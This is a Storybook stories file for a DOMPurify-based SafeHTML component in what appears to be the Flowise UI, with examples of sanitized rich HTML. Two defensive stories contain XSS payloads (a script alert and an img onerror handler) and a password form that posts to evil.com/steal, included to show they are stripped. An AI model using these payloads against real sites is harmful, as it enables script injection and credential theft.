import type { Meta, StoryObj } from '@storybook/react'
import { SafeHTML } from '@/ui-component/safe/SafeHTML'
import { Box, Typography } from '@mui/material'

const meta: Meta<typeof SafeHTML> = {
    title: 'Flowise/Components/Display/SafeHTML',
    component: SafeHTML,
    tags: ['autodocs'],
    parameters: {
        layout: 'padded',
        docs: {
            description: {
                component:
                    'Secure HTML renderer using DOMPurify. Whitelists safe tags (p, a, img, table, etc.) and attributes (href, src, class, etc.). Forbids script, object, embed, and event handlers for XSS protection.'
            }
        }
    },
    argTypes: {
        html: {
            description: 'HTML string to sanitize and render',
            control: 'text'
        },
        allowedTags: {
            description: 'Custom list of allowed HTML tags'
        },
        allowedAttributes: {
            description: 'Custom list of allowed HTML attributes'
        }
    },
    decorators: [
        (Story) => (
            <Box sx={{ maxWidth: 600, p: 2, border: '1px solid', borderColor: 'divider', borderRadius: 1 }}>
                <Story />
            </Box>
        )
    ]
}

export default meta
type Story = StoryObj<typeof SafeHTML>

export const Default: Story = {
    args: {
        html: '<p>This is a <strong>safe</strong> HTML paragraph with <em>italic</em> text.</p>'
    }
}

export const WithHeadings: Story = {
    args: {
        html: `
            <h1>Heading 1</h1>
            <h2>Heading 2</h2>
            <h3>Heading 3</h3>
            <p>Regular paragraph text below the headings.</p>
        `
    }
}

export const WithLists: Story = {
    args: {
        html: `
            <h3>Unordered List</h3>
            <ul>
                <li>First item</li>
                <li>Second item</li>
                <li>Third item</li>
            </ul>
            <h3>Ordered List</h3>
            <ol>
                <li>Step one</li>
                <li>Step two</li>
                <li>Step three</li>
            </ol>
        `
    }
}

export const WithLinks: Story = {
    args: {
        html: `
            <p>Visit <a href="https://flowiseai.com" title="Flowise Website">Flowise</a> for more information.</p>
            <p>Check out the <a href="https://docs.flowiseai.com">documentation</a>.</p>
        `
    }
}

export const WithTable: Story = {
    args: {
        html: `
            <table style="border-collapse: collapse; width: 100%;">
                <thead>
                    <tr>
                        <th style="border: 1px solid #ddd; padding: 8px;">Name</th>
                        <th style="border: 1px solid #ddd; padding: 8px;">Type</th>
                        <th style="border: 1px solid #ddd; padding: 8px;">Required</th>
                    </tr>
                </thead>
                <tbody>
                    <tr>
                        <td style="border: 1px solid #ddd; padding: 8px;">model</td>
                        <td style="border: 1px solid #ddd; padding: 8px;">string</td>
                        <td style="border: 1px solid #ddd; padding: 8px;">Yes</td>
                    </tr>
                    <tr>
                        <td style="border: 1px solid #ddd; padding: 8px;">temperature</td>
                        <td style="border: 1px solid #ddd; padding: 8px;">number</td>
                        <td style="border: 1px solid #ddd; padding: 8px;">No</td>
                    </tr>
                </tbody>
            </table>
        `
    }
}

export const WithBlockquote: Story = {
    args: {
        html: `
            <blockquote style="border-left: 4px solid #ccc; margin: 0; padding-left: 16px; color: #666;">
                <p>This is a blockquote. It can be used to highlight important information or quotes.</p>
            </blockquote>
        `
    }
}

export const WithCode: Story = {
    args: {
        html: `
            <p>Use the <code>flowiseClient.predict()</code> method to make predictions.</p>
            <pre style="background: #f4f4f4; padding: 12px; border-radius: 4px; overflow-x: auto;">
const response = await client.predict({
    chatflowId: 'your-id',
    question: 'Hello!'
});
            </pre>
        `
    }
}

export const WithImage: Story = {
    args: {
        html: `
            <p>Here's an image:</p>
            <img src="https://flowiseai.com/favicon.ico" alt="Flowise Logo" style="width: 64px; height: 64px;" />
            <p>Caption: Flowise Logo</p>
        `
    }
}

export const MaliciousScriptStripped: Story = {
    args: {
        html: `
            <p>Safe content here.</p>
            <script>alert('XSS Attack!')</script>
            <p>The script tag above is stripped out.</p>
            <img src="x" onerror="alert('XSS')">
            <p>Event handlers are also removed.</p>
        `
    },
    parameters: {
        docs: {
            description: {
                story: 'Demonstrates XSS protection - script tags and event handlers are stripped'
            }
        }
    }
}

export const MaliciousFormStripped: Story = {
    args: {
        html: `
            <p>User content:</p>
            <form action="https://evil.com/steal">
                <input type="text" name="password">
                <button type="submit">Submit</button>
            </form>
            <p>The form above is stripped for security.</p>
        `
    },
    parameters: {
        docs: {
            description: {
                story: 'Forms and inputs are forbidden tags and will be stripped'
            }
        }
    }
}

export const RichContent: Story = {
    args: {
        html: `
            <h2>Welcome to Flowise</h2>
            <p><strong>Flowise</strong> is an open-source, low-code platform for building <em>AI agents</em> and LLM applications.</p>

            <h3>Features</h3>
            <ul>
                <li>Visual workflow editor</li>
                <li>100+ integrations</li>
                <li>Easy deployment</li>
            </ul>

            <blockquote>
                <p>"The easiest way to build LLM apps"</p>
            </blockquote>

            <p>Learn more at <a href="https://flowiseai.com">flowiseai.com</a>.</p>
        `
    }
}

export const CustomAllowedTags: Story = {
    args: {
        html: '<p>Paragraph</p><div>Div content</div><span>Span content</span><custom>Custom tag</custom>',
        allowedTags: ['p', 'span']
    },
    parameters: {
        docs: {
            description: {
                story: 'Only p and span tags are allowed - div and custom tags are stripped'
            }
        }
    }
}

export const EmptyHTML: Story = {
    args: {
        html: ''
    }
}
